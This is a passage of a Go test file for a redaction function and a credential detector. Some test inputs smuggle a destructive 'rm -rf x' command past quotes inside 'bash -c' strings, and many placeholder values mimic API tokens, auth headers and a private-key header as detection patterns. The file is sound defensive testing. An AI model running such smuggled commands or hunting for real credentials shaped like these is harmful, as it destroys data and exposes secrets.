		// A name the text ends on, inside a quote, has nothing after it to read.
		`'token=`, `"TOKEN=`, `{"c":"'token=`, `'TOKEN='`, `"TOKEN="`, `"password=\`,
	} {
		if out := Text(in); out != in {
			t.Errorf("%s became %s", in, out)
		}
	}
	// A value glued on after the close is the name's, and is still redacted.
	for in, want := range map[string]string{
		`echo 'PASSWORD='hunter2hunter2 x`:       `echo 'PASSWORD='[redacted]`,
		`echo 'PASSWORD=' TOKEN=abcdefgh ; ls`:   `echo 'PASSWORD=' TOKEN=[redacted] ; ls`,
		`export PASSWORD='hunter2 hunter2' x`:    `export PASSWORD='[redacted]' x`,
		`bash -c "PASSWORD='hunter2 hunter2' x"`: `bash -c "PASSWORD=[redacted] x"`,
		// A quote the nested double quote does not close, an `$'...'` string, and
		// a quote that is no close of the string the name sits in.
		`bash -c 'echo "TOKEN=\" rm -rf x"'`:            `bash -c 'echo "TOKEN=[redacted]"'`,
		`bash -c "echo $'TOKEN=' ; rm -rf x; echo 'y'"`: `bash -c "echo $'TOKEN=[redacted]'"`,
		`$'TOKEN=' echo x`:                              `$'TOKEN='[redacted]`,
		`\n'é"}TOKEN=\ PASSWORD=`:                       `\n'é"}TOKEN=[redacted]`,
		// A later name in a JSON record's string, which in text that is not one
		// JSON document is a quoted string no shell reads again, runs to its close.
		"{\"c\":\"'PASSWORD=' TOKEN=b RMRZCMD3''\"}\n{\"c\":\"x\"}": "{\"c\":\"'PASSWORD=' TOKEN=[redacted]\"}\n{\"c\":\"x\"}",
	} {
		if got := Text(in); got != want {
			t.Errorf("%s became %s, want %s", in, got, want)
		}
	}
}

// A value is shaped like a credential by its own form; a name such as
// PASSWORD= alone is ordinary text's too. A flag one rule sets reaches no
// other.
func TestShapedReadsTheValueNotItsName(t *testing.T) {
	long := strings.Repeat("a1B2", 10)
	for _, s := range []string{
		"x ghp_" + long, "github_pat_" + long, "glpat-" + long, "xoxb-" + long, "ops_" + long, "sk-ant-" + long, "sk-" + long, "AIza" + strings.Repeat("b", 35), "AKIA" + strings.Repeat("A", 16), "eyJ" + long + "." + long + "." + long,
		"Authorization: Bearer " + long, "authorization: BEARER " + long, "https://user:pw@host/path",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nabc",
	} {
		if !Shaped(s) {
			t.Errorf("not shaped: %q", s)
		}
	}
	for _, s := range []string{"DB_PASSWORD=correcthorse run", "akia" + strings.Repeat("a", 16), "ls -la", "see https://host/path"} {
		if Shaped(s) {
			t.Errorf("shaped: %q", s)
		}
	}
}

// An authorization scheme's word followed by ordinary text is prose, a path
// or a command, not a credential: only a header or a token-like value is.
func TestShapedPassesTheWordTokenInOrdinaryText(t *testing.T) {
	for _, s := range []string{
		"grep -rn token core/internal/floor/shell.go",
		"git commit -m 'fix token validation-in-the-middleware'",
		"Pass the token through the request-handling-middleware before replying.",
		"the basic configuration-of-the-floor-in-one-place",
		"Bearer authentication-is-described-here-at-length",
		"grep token specs/core-rewrite/task-1.4",
		"token core/internal/floor/task1/shell.go",
	} {
		if Shaped(s) {
			t.Errorf("shaped: %q", s)
		}
	}
	for _, s := range []string{
		"curl -H 'Authorization: Bearer abcdefghijklmnopqrstuvwxyz'",
		"Proxy-Authorization: Basic dXNlcm5hbWU6cGFzc3dvcmQ=",
		"Authorization: token core/internal/floor/shell.go/x",
		"token 0123456789abcdef0123456789abcdef01234567",
		"Bearer AbC123dEf456GhI789jKl0",
		"basic dXNlcm5hbWU6cGFzc3dvcmQ=",
	} {
		if !Shaped(s) {
			t.Errorf("not shaped: %q", s)
		}
	}
}

// A scheme's word counts only where it opens a value: an identifier or a
// path after the word in a command or a message is ordinary work.
func TestShapedPassesAnIdentifierAfterASchemeWord(t *testing.T) {
	for _, s := range []string{
		"grep -rn token validateTokenWithOAuth2Provider",
		"grep -rn token src/Components/Button2/index.tsx",
		"git commit -m 'basic ConfigurationHandlerV2Implementation'",
		"auth: basic\nConfigurationHandlerV2Implementation: on",
	} {
		if Shaped(s) {
			t.Errorf("shaped: %q", s)
		}
	}
	for _, s := range []string{
		"curl --oauth2-bearer AbC123dEf456GhI789jKl0 https://host/x",
		"tool --auth-token AbC123dEf456GhI789jKl0",
		"X-Api-Auth: Bearer AbC123dEf456GhI789jKl0",
		`{"auth":"Bearer AbC123dEf456GhI789jKl0"}`,
		"AUTH='basic dXNlcm5hbWU6cGFzc3dvcmQ='",
	} {
		if !Shaped(s) {
			t.Errorf("not shaped: %q", s)
		}
	}
}

// A header is one whether its name is bare or a quoted key, as JSON and a
// header map write it, with the quotes escaped or not.
func TestShapedReadsAQuotedHeaderName(t *testing.T) {
	for _, s := range []string{
		`{"Authorization":"Bearer abcdefghijklmnopqrstuvwxyz"}`,
		`{"Authorization": "Bearer 123e4567-e89b-12d3-a456-426614174000"}`,
		`{\"Authorization\":\"Bearer abcdefghijklmnopqrstuvwxyz\"}`,
		`'authorization' : 'token abcdefghijklmnopqrstuvwxyz'`,
	} {
		if !Shaped(s) {
			t.Errorf("not shaped: %q", s)
		}
	}
	for _, s := range []string{
		`{"Authorization":"Bearer"}`,
		`the "authorization": "bearer" scheme is described-at-length-elsewhere`,
	} {
		if Shaped(s) {
			t.Errorf("shaped: %q", s)
		}
	}
}
